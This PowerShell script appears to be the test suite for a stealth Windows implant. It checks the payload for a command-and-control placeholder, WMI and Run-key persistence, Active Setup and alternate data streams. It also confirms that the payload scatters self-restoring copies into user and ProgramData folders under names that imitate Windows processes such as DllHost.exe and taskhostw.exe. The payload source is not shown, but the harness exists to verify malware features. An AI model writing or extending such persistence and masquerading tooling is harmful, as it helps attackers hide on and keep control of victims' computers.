$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $MyInvocation.MyCommand.Path
$script:fails = 0
$script:warns = 0
function Pass([string]$m) { Write-Host "PASS $m" }
function Fail([string]$m) { Write-Host "FAIL $m"; $script:fails++ }
function Warn([string]$m) { Write-Host "WARN $m"; $script:warns++ }

# 1. parse checks
foreach ($f in 'payload.ps1', 'panel.ps1', 'install.ps1') {
    $t = $null; $e = $null
    [void][Management.Automation.Language.Parser]::ParseFile((Join-Path $root $f), [ref]$t, [ref]$e)
    if ($e.Count -eq 0) { Pass "parse $f" } else { Fail "parse $f ($($e.Count) errors): $($e[0].Message)" }
}

$panelText = Get-Content -Raw -LiteralPath (Join-Path $root 'panel.ps1')
$node = (Get-Command node -ErrorAction SilentlyContinue).Source
if (-not $node) {
    Fail 'node-check: node not found'
} elseif ($panelText -match '(?s)<script>(.*?)</script>') {
    $js = $Matches[1]
    $tmpJs = Join-Path ([IO.Path]::GetTempPath()) ("stealth-js-" + [guid]::NewGuid().ToString('N') + '.js')
    try {
        [IO.File]::WriteAllText($tmpJs, $js)
        $out = & $node --check $tmpJs 2>&1 | Out-String
        if ($LASTEXITCODE -eq 0) { Pass 'node-check panel inline JS' } else { Fail "node-check panel inline JS: $($out.Trim())" }
    } finally {
        Remove-Item -LiteralPath $tmpJs -Force -ErrorAction SilentlyContinue
    }
} else {
    Fail 'node-check: no <script> block in panel.ps1'
}

# 2. payload markers
$payloadPath = Join-Path $root 'payload.ps1'
$payload = Get-Content -Raw -LiteralPath $payloadPath
foreach ($m in '__DEFAULT_C2__', 'Install-Scatter', 'Restore-Scatter', 'Protect-RuntimeFile') {
    if ($payload.Contains($m)) { Pass "marker $m" } else { Fail "marker $m missing" }
}
if ($payload -match '(?m)^\s*function\s+Install-WmiPersist\b') { Pass 'marker Install-WmiPersist' } else { Warn 'marker Install-WmiPersist absent' }

# 3. sandbox scatter test (child process env only; real user dirs untouched)
$sb = Join-Path ([IO.Path]::GetTempPath()) ("stealth-sb-" + [guid]::NewGuid().ToString('N'))
$dummy = $null
$spawned = @()
try {
    $pd = Join-Path $sb 'ProgramData'
    $la = Join-Path $sb 'LocalAppData'
    $ra = Join-Path $sb 'Roaming'
    $win = Join-Path $sb 'Windows'
    foreach ($d in $pd, $la, $ra, $win) { New-Item -ItemType Directory -Force -Path $d | Out-Null }

    $sbPayload = Join-Path $sb 'payload.ps1'
    Copy-Item -LiteralPath $payloadPath -Destination $sbPayload -Force
    $canon = Join-Path $pd 'Runtime'
    New-Item -ItemType Directory -Force -Path $canon | Out-Null
    Copy-Item -LiteralPath $sbPayload -Destination (Join-Path $canon 'Runtime.ps1') -Force
    [IO.File]::WriteAllText((Join-Path $canon 'RuntimeBroker.exe'), 'dummy-exe')
    [IO.File]::WriteAllText((Join-Path $canon 'Runtime.vbs'), 'dummy-vbs')
    $canonHash = (Get-FileHash -LiteralPath (Join-Path $canon 'Runtime.ps1') -Algorithm SHA256).Hash

    $dummy = Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden -PassThru -ArgumentList "-NoProfile -Command `"Start-Sleep 25 # payload.ps1`""
    Start-Sleep -Milliseconds 500

    $psi = New-Object Diagnostics.ProcessStartInfo
    $psi.FileName = 'powershell.exe'
    $psi.Arguments = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -File `"$sbPayload`" -Watch"
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $psi.EnvironmentVariables['ProgramData'] = $pd
    $psi.EnvironmentVariables['LOCALAPPDATA'] = $la
    $psi.EnvironmentVariables['APPDATA'] = $ra
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if ($isAdmin) { Warn 'test running elevated: scatter test may also touch real %SystemRoot%\Temp\Runtime (RT5)' }
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $proc = [Diagnostics.Process]::Start($psi)
    $exited = $proc.WaitForExit(20000)
    $sw.Stop()
    if (-not $exited) {
        try { $proc.Kill() } catch {}
        Fail 'scatter -Watch timed out after 20s'
    } elseif ($proc.ExitCode -ne 0) {
        Fail "scatter -Watch exit code $($proc.ExitCode)"
    } else {
        Pass ("scatter -Watch exited in {0:N1}s" -f $sw.Elapsed.TotalSeconds)
    }
    if ($dummy -and -not $dummy.HasExited) { try { $dummy.Kill() } catch {} }
    $dummy = $null
    Start-Sleep -Milliseconds 300

    $spawned = @(Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like "*$sb*" -and $_.CommandLine -notlike '*-Watch*' -and $_.ProcessId -ne $PID })
    if ($spawned.Count -eq 0) { Pass 'scatter -Watch spawned no main payload' } else { Warn "scatter -Watch spawned main payload pid(s) $($spawned.ProcessId -join ',')" }

    $targets = @(
        @{ Name = 'RT2'; Dir = (Join-Path $la 'Microsoft\Runtime'); Exe = 'DllHost.exe' },
        @{ Name = 'RT3'; Dir = (Join-Path $ra 'Microsoft\Runtime'); Exe = 'WWAHost.exe' },
        @{ Name = 'RT4'; Dir = (Join-Path $pd 'Microsoft\Windows\Runtime'); Exe = 'taskhostw.exe' }
    )
    foreach ($t in $targets) {
        $rs = Join-Path $t.Dir 'Runtime.ps1'
        $ok = (Test-Path -LiteralPath $rs -PathType Leaf) -and (Test-Path -LiteralPath (Join-Path $t.Dir $t.Exe) -PathType Leaf) -and (Test-Path -LiteralPath (Join-Path $t.Dir 'Runtime.vbs') -PathType Leaf)
        if ($ok -and (Get-FileHash -LiteralPath $rs -Algorithm SHA256).Hash -eq $canonHash) {
            Pass "scatter restore $($t.Name) ($($t.Dir.Substring($sb.Length)))"
        } else {
            Fail "scatter restore $($t.Name) incomplete at $($t.Dir)"
        }
    }
} catch {
    Fail "sandbox scatter test error: $($_.Exception.Message)"
} finally {
    if ($dummy -and -not $dummy.HasExited) { try { $dummy.Kill() } catch {} }
    foreach ($p in $spawned) { try { Stop-Process -Id $p.ProcessId -Force -ErrorAction SilentlyContinue } catch {} }
    Start-Sleep -Milliseconds 200
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" | Where-Object { $_.CommandLine -like "*$sb*" } | ForEach-Object { try { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue } catch {} }
    if (Test-Path -LiteralPath $sb) {
        & attrib -h -s -r "$sb\*" /s /d 2>$null | Out-Null
        Remove-Item -LiteralPath $sb -Recurse -Force -ErrorAction SilentlyContinue
    }
    if (Test-Path -LiteralPath $sb) { Write-Host "WARN sandbox cleanup leftover: $sb" }
}

# 4. ADS / registry / Active Setup markers
$opt = @(
    @{ Name = 'ADS marker'; Pattern = 'Zone\.Identifier|AlternateDataStream|-Stream\s|:\$DATA' },
    @{ Name = 'registry stash/Run'; Pattern = 'CurrentVersion\\Runtime|CurrentVersion\\Run' },
    @{ Name = 'Active Setup'; Pattern = 'Active Setup' }
)
foreach ($o in $opt) {
    if ($payload -match $o.Pattern) { Pass $o.Name } else { Warn "$($o.Name) absent" }
}

Write-Host ("RESULT fails={0} warns={1}" -f $script:fails, $script:warns)
if ($script:fails -gt 0) { exit 1 } else { exit 0 }
